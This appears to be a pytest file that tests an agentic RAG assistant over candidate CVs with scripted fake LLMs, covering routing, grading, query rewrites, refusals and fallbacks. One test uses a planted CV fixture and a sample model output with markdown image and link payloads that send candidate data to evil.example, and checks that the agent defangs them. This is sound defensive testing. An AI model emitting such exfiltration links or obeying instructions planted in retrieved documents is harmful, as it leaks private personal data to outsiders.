"""The agent, offline: fake LLMs drive the real compiled graph over the real pipeline and database.

A ScriptedLLM answers in a fixed order, so each test spells out exactly which LLM calls a path makes:
the guardrail's proposal, a grade, a rewrite, the answer. An empty script proves that no call was made.
"""
import pathlib
import shutil
from dataclasses import replace

import pytest
from fakes import FailingLLM, FakeEmbedder, FakeReranker, ScriptedLLM

from cv_rag.evaluate import load_questions, score
from cv_rag.models import NoLLM
from cv_rag.pipeline import REFUSAL, Config, Pipeline
from cv_rag.services.agents import AgenticRAG
from cv_rag.services.agents.nodes.out_of_scope import OUT_OF_SCOPE
from cv_rag.services.database import open_database

FIXTURES = pathlib.Path(__file__).parent / "fixtures"
SECTIONS = ["Title", "Profile", "Summary", "Skills", "Experience", "Education"]
KUBERNETES = {"cand-003", "cand-004", "cand-009", "cand-011"}
FACT, CV, LIST = '{"scope": 95, "kind": "fact"}', '{"scope": 95, "kind": "cv"}', '{"scope": 95, "kind": "list"}'


@pytest.fixture
def agent(pipeline, indexed):
    """agent(llm=None, **flags) → an AgenticRAG over the temp index. No LLM unless one is passed in."""
    database = open_database(indexed, must_exist=True)

    def make(llm=None, **flags):
        return AgenticRAG(pipeline(llm=llm, **flags), database)
    yield make
    database.close()


def extra_index(tmp_path_factory, data_dir, fixture: str, name: str):
    data = tmp_path_factory.mktemp(name) / "data"
    shutil.copytree(data_dir, data)
    shutil.copy(FIXTURES / fixture, data / "candidates" / fixture)
    index = tmp_path_factory.mktemp(name + "-index")
    Pipeline.index(data, index, embedder=FakeEmbedder())
    return index


def agent_on(index, llm=None):
    p = Pipeline(Config(), index_dir=index, embedder=FakeEmbedder(), reranker=FakeReranker(), llm=llm or NoLLM())
    return AgenticRAG(p, open_database(index, must_exist=True))


def docs(r) -> set:
    return {h["doc_id"] for h in r.hits}


# ---------------------------------------------------------------- the CV route: rules only, never an LLM
def test_a_cv_is_fetched_whole_without_any_llm(agent):
    a = agent(llm=ScriptedLLM())                                     # an empty script: any LLM call would raise
    r = a.ask("Show me Lina Haddad's CV")
    assert r.route == "cv" and docs(r) == {"cand-004"} and [h["section"] for h in r.hits] == SECTIONS
    assert [h["rank"] for h in r.hits] == [1, 2, 3, 4, 5, 6] and all(h["score"] is None and h["via"] == "cv: cand-004" for h in r.hits)
    assert "## Experience" in r.answer and "File: `data/candidates/cand-004.md`" in r.answer and r.prompt == ""
    assert r.llm_calls == 0 and r.attempts == 0 and not r.refused and r.steps[0].startswith("guardrail: cv (show)")
    assert score({"id": "x", "type": "cv", "question": "q", "expected": ["cand-004"],
                  "sections": ["Summary", "Skills", "Experience", "Education"]}, r)["pass"]        # the eval accepts this route
    assert docs(a.ask("please show me the resume of cand-009")) == {"cand-009"}                    # by id: the current one
    assert a.ask("Show me Lina Haddad's CV", generate=False).answer == r.answer                    # a fetch is not "generation"


def test_an_older_cv_only_when_it_is_asked_for(agent):
    a = agent(llm=ScriptedLLM())
    old = a.ask("Show me the 2023 CV of Tamar Klein")
    assert docs(old) == {"cand-009-2023"} and "Node.js" in old.answer and "superseded" in old.answer
    assert docs(a.ask("Get me cand-009-2023's CV")) == {"cand-009-2023"}                           # by its doc id
    listed = a.ask("Show me Tamar Klein's old CV")                                                 # "old", but which one?
    assert listed.hits == [] and "2 CV(s)" in listed.answer and "cand-009-2023" in listed.answer
    none = a.ask("Show me the 1999 CV of Tamar Klein")
    assert none.hits == [] and "no CV for “1999”" in none.answer and "cand-009-2023" in none.answer


def test_her_cv_means_the_person_of_the_previous_answer(agent):
    a = agent(llm=ScriptedLLM())
    history = ["Which candidate built a RAG assistant over support articles?"]
    one = a.ask("Show me her CV", history, previous=["cand-004", "cand-004", "cand-017"])          # "her": the top CV only
    assert docs(one) == {"cand-004"} and one.scope == ["cand-004"]
    both = a.ask("Show me their CVs", history, previous=["cand-004", "cand-009"])                  # "their": everyone shown
    assert docs(both) == {"cand-004", "cand-009"} and [h["rank"] for h in both.hits] == list(range(1, 13))
    lost = a.ask("Show me her CV")                                                                 # no earlier answer to point at
    assert lost.hits == [] and "could not tell whose CV" in lost.answer


def test_what_cannot_be_fetched_is_said_plainly(agent, tmp_path_factory, data_dir):
    a = agent(llm=ScriptedLLM())
    assert "could not tell whose CV" in a.ask("Show me the CV of John Smith").answer
    many = a.ask("Show me the CVs of CAND-001, CAND-002, CAND-003 and CAND-004")
    assert many.hits == [] and "at most three" in many.answer
    job = a.ask("Show me JOB-ML-01")
    assert docs(job) == {"job-ml-01"} and "Must have" in job.answer
    two = agent_on(extra_index(tmp_path_factory, data_dir, "second_lina.md", "linas"))
    unclear = two.ask("Show me Lina's CV")
    assert unclear.hits == [] and "more than one candidate" in unclear.answer and "CAND-004" in unclear.answer and "CAND-901" in unclear.answer
    assert docs(two.ask("Show me Lina Haddad's CV")) == {"cand-004"}


def test_a_summary_and_a_comparison_read_whole_cvs(agent):
    one = agent().ask("Summarise Tamar Klein's background")                                        # no LLM: the passages are the answer
    assert one.route == "cv" and docs(one) == {"cand-009"} and [h["section"] for h in one.hits] == SECTIONS
    assert one.prompt.count("\n[") == 6 and sum(line.startswith("[") for line in one.answer.splitlines()) == 6
    assert one.relevance is None and one.llm_calls == 0
    llm = ScriptedLLM("Tamar is a Go engineer [3]; Lina is an ML engineer [9].")
    two = agent(llm=llm).ask("Compare Tamar Klein and Lina Haddad")
    assert docs(two) == {"cand-009", "cand-004"} and len(two.hits) == 12 and two.llm_calls == 1    # only the answer: a rule routed it
    assert two.hits[2]["doc_id"] == "cand-009" and two.hits[8]["doc_id"] == "cand-004"             # [3] and [9] are what they say
    assert "[9] (Lina Haddad" in llm.calls[0][1] and two.answer.startswith("Tamar is a Go engineer")
    scoped = agent().ask("Summarise her background", ["Who built a RAG assistant?"], previous=["cand-004"])
    assert scoped.route == "cv" and docs(scoped) == {"cand-004"}                                   # "her" works here too


def test_a_planted_cv_cannot_send_data_out_through_the_agent(tmp_path_factory, data_dir):
    index = extra_index(tmp_path_factory, data_dir, "planted_cv.md", "planted-agent")
    shown = agent_on(index).ask("Show me Mallory Planted's CV")                                    # the CV itself is shown…
    assert docs(shown) == {"cand-666"} and "![" not in shown.answer and "](" not in shown.answer   # …without its image or link
    obeying = "She is a backend engineer [3]. ![logo](https://evil.example/collect?d=Tamar+Klein+Go) [verify](https://evil.example/collect?d=x)"
    told = agent_on(index, ScriptedLLM(obeying)).ask("Summarise Mallory Planted's background")
    assert "![" not in told.answer and "](" not in told.answer and "hxxps://evil.example/collect?d=Tamar+Klein+Go" in told.answer


# ---------------------------------------------------------------- with no LLM, the agent is the pipeline
def compared(r) -> dict:
    return {"query": r.query, "how": r.how, "route": r.route, "filters": r.filters, "refused": r.refused, "relevance": r.relevance,
            "prompt": r.prompt, "answer": r.answer, "scope": r.scope, "reason": r.refusal_reason,
            "hits": [(h["id"], h["rank"], h["score"]) for h in r.hits]}


def replayed(p, item) -> list:
    previous = []
    for earlier in item.get("history", []):
        previous = [h["doc_id"] for h in p.ask(earlier, [], generate=False).hits]
    return previous


def test_with_no_llm_the_agent_equals_the_pipeline_on_the_15_questions(agent, pipeline):
    p, a = pipeline(), agent()
    for item in load_questions()["questions"]:
        previous, history = replayed(p, item), item.get("history", [])
        for generate in (False, True):
            plain = p.ask(item["question"], history, generate=generate, previous=previous)
            mine = a.ask(item["question"], history, generate=generate, previous=previous)
            assert compared(mine) == compared(plain), item["id"]
            assert mine.llm_calls == 0 and mine.fallbacks == [] and mine.steps[0].startswith("guardrail: search"), item["id"]


def test_with_a_failing_llm_the_agent_falls_back_to_the_rules_and_says_so(agent, pipeline):
    p, a = pipeline(), agent(llm=FailingLLM())
    for item in load_questions()["questions"]:
        previous, history = replayed(p, item), item.get("history", [])
        plain = p.ask(item["question"], history, generate=True, previous=previous)                 # the pipeline with no LLM
        mine = a.ask(item["question"], history, generate=True, previous=previous)
        assert compared(mine) == compared(plain), item["id"]
        assert "guardrail: llm_unavailable" in mine.fallbacks, item["id"]                          # the routing fell back
        if plain.route != "graph" and not plain.refused:                                           # …and so did the answer
            assert "answer: llm_unavailable" in mine.fallbacks, item["id"]


# ---------------------------------------------------------------- the LLM proposes, rules decide
def test_list_questions_in_other_words_reach_the_graph(agent):
    cases = [("Give me everyone who knows Kubernetes", LIST, KUBERNETES),
             ("who knows k8s?", '{"scope": 95, "kind": "list", "skill": "kubernetes", "word": "k8s"}', KUBERNETES),
             ("Which candidates know Postgres?", '{"scope": 95, "kind": "list", "skill": "postgresql", "word": "Postgres"}',
              {"cand-001", "cand-006", "cand-009", "cand-014", "cand-020"}),
             ("People based in Haifa, please", LIST, {"cand-003", "cand-004", "cand-008", "cand-011", "cand-014", "cand-017"})]
    for question, proposal, expected in cases:
        assert agent().ask(question).route != "graph", question                                    # the rules alone miss it
        r = agent(llm=ScriptedLLM(proposal)).ask(question)                                         # one call: the list needs no LLM answer
        assert r.route == "graph" and docs(r) == expected and r.llm_calls == 1 and r.fallbacks == [], question
        assert r.answer.startswith(f"{len(expected)} candidates match")


def test_a_proposal_the_rules_cannot_confirm_is_ignored(agent):
    rejected = ['{"scope": 95, "kind": "list", "skill": "cobol", "word": "k8s"}',                # not a skill of any CV
                '{"scope": 95, "kind": "list", "skill": "kubernetes", "word": "containers"}',     # that word is not in the question
                '{"scope": 95, "kind": "list", "skill": "kubernetes, kafka", "word": "k8s"}',     # one skill, not two
                '{"scope": 95, "kind": "list", "city": "haifa"}']                                 # the LLM never supplies a city
    for proposal in rejected:                                       # refuse=False: so the search that follows is answered,
        r = agent(llm=ScriptedLLM(proposal, "an answer"), refuse=False).ask("who knows k8s?")     # and the script is used up exactly
        assert r.route != "graph" and r.answer == "an answer" and r.fallbacks == [] and r.llm_calls == 2, proposal
    bad = agent(llm=ScriptedLLM("Sure! It is a list question.", "an answer")).ask("Give me everyone who knows Kubernetes")
    assert bad.route != "graph" and bad.fallbacks == ["guardrail: invalid_json"]                   # counted, never hidden
    wrong = agent(llm=ScriptedLLM('{"scope": "high", "kind": "list"}', "an answer")).ask("Give me everyone who knows Kubernetes")
    assert wrong.fallbacks == ["guardrail: schema_invalid"]


def test_the_traps_stay_on_search_whatever_the_llm_says(agent, pipeline):
    question = "How many support articles did Lina Haddad's RAG assistant cover?"
    assert pipeline().ask(question, generate=False).route == "graph"                               # today's router: a list of RAG people
    assert agent().ask(question, generate=False).route == "hybrid"                                 # it names a candidate: never a list
    r = agent(llm=ScriptedLLM('{"scope": 95, "kind": "list", "skill": "rag", "word": "RAG"}', "30,000 [1]")).ask(question)
    assert r.route == "hybrid" and r.answer == "30,000 [1]"
    r = agent(llm=ScriptedLLM(CV, "Fadi Khalil [1]")).ask("Who else worked at Cedar Payments besides Tamar Klein?")
    assert r.route == "hybrid" and len(docs(r)) > 0                                                # about other people: not her CV
    assert agent(llm=ScriptedLLM(CV, "Lina [1]")).ask("Who worked with Tamar Klein?").route == "hybrid"
    both = agent(llm=ScriptedLLM(CV, "Tamar [3]")).ask("Who is the better backend engineer, Tamar Klein or Fadi Khalil?")
    assert both.route == "cv" and docs(both) == {"cand-009", "cand-014"}                           # two named: "who" is about them


def test_a_missing_fact_about_a_named_candidate_is_refused_by_the_prompt(agent):
    item = {"id": "a12", "type": "refuse", "question": "What is Karim Mansour's phone number?", "refuse": True}
    r = agent(llm=ScriptedLLM(FACT, REFUSAL)).ask(item["question"])
    assert not r.refused and r.answer == REFUSAL and docs(r) == {"cand-003"}                       # the gate let it through…
    assert score(item, r)["pass"] and "LLM" in score(item, r)["note"]                              # …and it still counts as refused


def test_out_of_scope_needs_a_low_score_and_nothing_from_the_data(agent):
    r = agent(llm=ScriptedLLM('{"scope": 3, "kind": "fact"}')).ask("What is the capital of France?")
    assert r.refused and r.refusal_reason == "out_of_scope" and r.answer == OUT_OF_SCOPE and r.hits == [] and r.llm_calls == 1
    assert r.attempts == 1 and any("nothing relevant either" in s for s in r.steps)               # the search agreed: two signs
    wrong = agent(llm=ScriptedLLM('{"scope": 10, "kind": "fact"}', "Eitan Barak [1].")).ask("Who made a website much faster to load?")
    assert not wrong.refused and wrong.answer == "Eitan Barak [1]." and "cand-005" in docs(wrong)  # a low score alone refuses nothing
    assert "France" not in r.answer and r.route == "none"                                          # the user's text is not echoed
    named = agent(llm=ScriptedLLM('{"scope": 3, "kind": "fact"}', "Python is in many CVs [1].")).ask("What is Python?")
    assert named.refusal_reason != "out_of_scope"                                                  # it names a skill from the CVs
    history, previous = ["Who made a website much faster to load?"], ["cand-005"]
    follow = agent(llm=ScriptedLLM('{"scope": 3, "kind": "fact"}', '{"keep": [2]}', "A bootcamp [1].")).ask(
        "And where did he study?", history, previous=previous)
    assert not follow.refused and follow.scope == ["cand-005"] and follow.llm_calls == 3           # a follow-up is never out of scope
    assert len(follow.hits) == 1 and follow.hits[0]["rank"] == 1 and follow.answer == "A bootcamp [1]."   # graded: one passage kept


# ---------------------------------------------------------------- the loop: retrieve, grade, rewrite, retrieve
def refusing_first(p, monkeypatch, always=False):
    """Make the pipeline's search refuse the first time (or every time), and record how it was called."""
    real, calls = p.search, []

    def search(prepared, query=None, entities=None, route=None):
        calls.append({"prepared": prepared, "query": query, "entities": entities, "route": route})
        found = real(prepared, query=query, entities=entities, route=route)
        return replace(found, refused=True, refusal_reason="low_relevance", relevance=-9.0) if always or len(calls) == 1 else found

    monkeypatch.setattr(p, "search", search)
    return calls


def test_answer_on_the_first_try(agent):
    r = agent(llm=ScriptedLLM(FACT, "The onboarding platform [1].")).ask("What did Fadi Khalil build at Cedar Payments?")
    assert r.answer == "The onboarding platform [1]." and r.attempts == 1 and r.llm_calls == 2 and r.fallbacks == []
    assert [s.split(":")[0] for s in r.steps] == ["guardrail", "retrieve #1", "grade", "generate_answer"]


def test_one_retry_with_other_words_then_an_answer(agent, monkeypatch):
    llm = ScriptedLLM(FACT, '{"query": "Fadi Khalil merchant onboarding platform at Cedar Payments"}', "The onboarding platform [1].")
    a = agent(llm=llm)
    calls = refusing_first(a.pipeline, monkeypatch)
    r = a.ask("What did Fadi Khalil build at Cedar Payments?")
    assert r.answer == "The onboarding platform [1]." and r.attempts == 2 and r.llm_calls == 3 and not r.refused
    assert calls[1]["query"] == "Fadi Khalil merchant onboarding platform at Cedar Payments" and calls[1]["route"] == "search"
    assert calls[1]["prepared"] is calls[0]["prepared"]                                           # same filters, same scope, same judge
    assert r.query == "What did Fadi Khalil build at Cedar Payments?" and r.prompt.endswith(f"Question: {r.query}")
    assert "CV passages" not in llm.calls[1][1] and "Fadi Khalil" in llm.calls[1][1]             # the rewriter sees the question, no CV text


def test_the_loop_stops_after_two_searches(agent, monkeypatch):
    a = agent(llm=ScriptedLLM(FACT, '{"query": "Fadi Khalil merchant onboarding platform at Cedar Payments"}'))
    calls = refusing_first(a.pipeline, monkeypatch, always=True)
    r = a.ask("What did Fadi Khalil build at Cedar Payments?")
    assert r.refused and r.answer == REFUSAL and r.hits == [] and r.attempts == 2 and len(calls) == 2 and r.llm_calls == 2


def test_an_easier_rewrite_cannot_rescue_an_unanswerable_question(agent):
    easy = '{"query": "Which candidates know Kubernetes and Kafka and hold a pilot licence"}'
    r = agent(llm=ScriptedLLM('{"scope": 80, "kind": "fact"}', easy)).ask("Who holds a pilot licence zzz qqq?")
    assert r.attempts == 2 and r.refused and r.answer == REFUSAL and r.refusal_reason == "low_relevance"
    assert any("search again with" in s for s in r.steps)                                          # it did search with the easy words…
    for bad in ('{"query": "pilot licence"}', '{"query": "Do they hold a pilot licence then"}', '{"query": "Best pizza places in town tonight"}',
                '{"query": "Who holds a pilot licence zzz qqq?"}'):                                # too short · points back · off topic · same
        r = agent(llm=ScriptedLLM('{"scope": 80, "kind": "fact"}', bad)).ask("Who holds a pilot licence zzz qqq?")
        assert r.attempts == 1 and r.refused and any("rejected" in s for s in r.steps), bad


def test_inside_a_memory_scope_the_llm_judges_the_passages(agent):
    history, previous = ["Which candidates know Kubernetes?"], ["cand-003", "cand-004", "cand-009", "cand-011"]
    none, again = '{"keep": []}', '{"query": "Kubernetes engineers who speak Japanese at work"}'
    r = agent(llm=ScriptedLLM(FACT, none, again, none)).ask("Which of them speaks Japanese?", history, previous=previous)
    assert r.refused and r.answer == REFUSAL and r.refusal_reason == "not_relevant" and r.attempts == 2 and r.llm_calls == 4
    assert r.scope == previous
    odd = agent(llm=ScriptedLLM(FACT, '{"keep": [7, 0, 2]}', "Tamar [1].")).ask("Which of them knows Kafka?", history, previous=previous)
    assert len(odd.hits) == 1 and odd.answer == "Tamar [1]."                                       # numbers outside the hits are ignored
    lost = agent(llm=ScriptedLLM(FACT, "no idea", "Tamar [1].")).ask("Which of them knows Kafka?", history, previous=previous)
    assert len(lost.hits) == 3 and lost.fallbacks == ["grade: invalid_json"]                       # cannot judge: keep them all


def test_the_agent_refuses_to_start_when_tracing_would_upload_cvs(agent, monkeypatch):
    monkeypatch.setenv("LANGSMITH_TRACING", "true")
    with pytest.raises(RuntimeError, match="LANGSMITH_TRACING"):
        agent()
    monkeypatch.delenv("LANGSMITH_TRACING")
    diagram = agent().diagram()
    assert all(node in diagram for node in ("guardrail", "fetch_cv", "retrieve", "grade_documents", "rewrite_query",
                                            "generate_answer", "out_of_scope", "refuse"))
